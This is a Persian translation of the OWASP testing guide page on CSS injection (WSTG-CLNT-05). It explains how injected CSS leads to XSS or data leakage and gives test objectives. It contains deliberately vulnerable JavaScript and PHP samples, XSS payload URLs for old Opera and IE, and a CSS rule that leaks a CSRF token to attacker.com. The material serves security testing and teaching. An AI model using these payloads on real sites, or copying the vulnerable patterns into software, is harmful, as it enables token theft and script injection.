# آزمایش تزریق CSS

*Testing for CSS Injection*

|شناسه|
|---|
|WSTG-CLNT-05|

## خلاصه

آسیب‌پذیری تزریق CSS به معنای امکان تزریق کد CSS دلخواه در بافت یک وب‌سایت مورداعتماد است که در مرورگر قربانی نمایش داده می‌شود. تأثیر این آسیب‌پذیری به Payload CSS تزریق‌شده بستگی دارد و ممکن است به اسکریپت‌نویسی بین‌سایتی یا نشت داده منجر شود.

این آسیب‌پذیری زمانی رخ می‌دهد که برنامه به CSS تأمین‌شده توسط کاربر اجازه دهد با شیوه‌نامه‌های مشروع برنامه تداخل ایجاد کند. تزریق کد در بافت CSS در شرایط خاص می‌تواند به مهاجم امکان اجرای جاوااسکریپت بدهد یا از طریق سلکتورهای CSS و توابعی که قادر به تولید درخواست HTTP هستند، مقادیر حساس را استخراج کند. به‌طور کلی، اجازه دادن به کاربران برای سفارشی‌سازی صفحات با فایل‌های CSS دلخواه ریسک قابل‌توجهی دارد.

کد جاوااسکریپت زیر نمونه‌ای از اسکریپت آسیب‌پذیر را نشان می‌دهد که در آن مهاجم می‌تواند `location.hash` (منبع) را کنترل کند و مقدار آن به `cssText` (سینک) می‌رسد. این حالت خاص ممکن است در نسخه‌های قدیمی مرورگر به XSS مبتنی بر DOM منجر شود؛ برای اطلاعات بیشتر، به [برگه تقلب جلوگیری از XSS مبتنی بر DOM](https://cheatsheetseries.owasp.org/cheatsheets/DOM_based_XSS_Prevention_Cheat_Sheet.html) مراجعه کنید.

```html
<a id="a1">Click me</a>
<script>
    if (location.hash.slice(1)) {
    document.getElementById("a1").style.cssText = "color: " + location.hash.slice(1);
    }
</script>
```

مهاجم می‌تواند با درخواست از قربانی برای بازدید از URLهای زیر او را هدف بگیرد:

- `www.victim.com/#red;-o-link:'<javascript:alert(1)>';-o-link-source:current;` (Opera \[8,12\])
- `www.victim.com/#red;-:expression(alert(URL=1));` (IE 7/8)

همین آسیب‌پذیری ممکن است در مورد XSS بازتابی هم ظاهر شود، مثلاً در کد PHP زیر:

```html
<style>
p {
    color: <?php echo $_GET['color']; ?>;
    text-align: center;
}
</style>
```

سناریوهای حملهٔ دیگری شامل توانایی استخراج داده از طریق به‌کارگیری قواعد خالص CSS است. چنین حملاتی را می‌توان از طریق سلکتورهای CSS انجام داد که به نشت داده منجر می‌شود، مثلاً توکن‌های CSRF.

در ادامه مثالی از کدی آمده است که تلاش می‌کند ورودی‌ای با `name` مطابق `csrf_token` و `value`ای که با `a` شروع می‌شود انتخاب کند. با استفاده از حملهٔ نیروی بی‌رحم برای تعیین `value` آن ویژگی، ممکن است حمله‌ای انجام شود که مقدار را به دامنهٔ مهاجم بفرستد؛ مثلاً با تلاش برای تنظیم یک تصویر پس‌زمینه روی عنصر ورودی انتخاب‌شده.

```html
<style>
input[name=csrf_token][value=^a] {
    background-image: url(http://attacker.com/log?a);
}
</style>
```

حملات دیگری با استفاده از محتوای درخواستی مثل CSS در سخنرانی [Mario Heiderich با عنوان «Got Your Nose»](https://www.youtube.com/watch?v=FIQvAaZj_HA) در یوتیوب برجسته شده‌اند.

## اهداف آزمایش

- شناسایی نقاط تزریق CSS.
- ارزیابی تأثیر تزریق.

## روش انجام آزمایش

کد باید تحلیل شود تا مشخص شود آیا به کاربر اجازهٔ تزریق محتوا در بافت CSS داده می‌شود یا نه. به‌ویژه، نحوه‌ای که وب‌سایت بر اساس ورودی‌ها قواعد CSS را برمی‌گرداند باید بازرسی شود.

مثال پایه زیر را در نظر بگیرید:

```html
<a id="a1">Click me</a>
<b>Hi</b>
<script>
    $("a").click(function(){
        $("b").attr("style","color: " + location.hash.slice(1));
    });
</script>
```

کد بالا شامل منبع `location.hash` تحت کنترل مهاجم است و مقدار آن می‌تواند مستقیماً به ویژگی `style` یک عنصر HTML تزریق شود. همان‌طور که اشاره شد، نتیجهٔ این تزریق به مرورگر مورد استفاده و Payload ارسالی بستگی دارد.

صفحه‌های زیر مثال‌هایی از آسیب‌پذیری‌های تزریق CSS ارائه می‌دهند:

- [Password "cracker" via CSS and HTML5](http://html5sec.org/invalid/?length=25)
- [CSS attribute reading](http://eaea.sirdarckcat.net/cssar/v2/)
- [JavaScript based attacks using `CSSStyleDeclaration` with unescaped input](https://github.com/wisec/domxsswiki/wiki/CSS-Text-sink)

برای منابع بیشتر OWASP دربارهٔ جلوگیری از تزریق CSS، به [برگه تقلب ایمن‌سازی شیوه‌نامه‌های آبشاری](https://cheatsheetseries.owasp.org/cheatsheets/Securing_Cascading_Style_Sheets_Cheat_Sheet.html) مراجعه کنید.
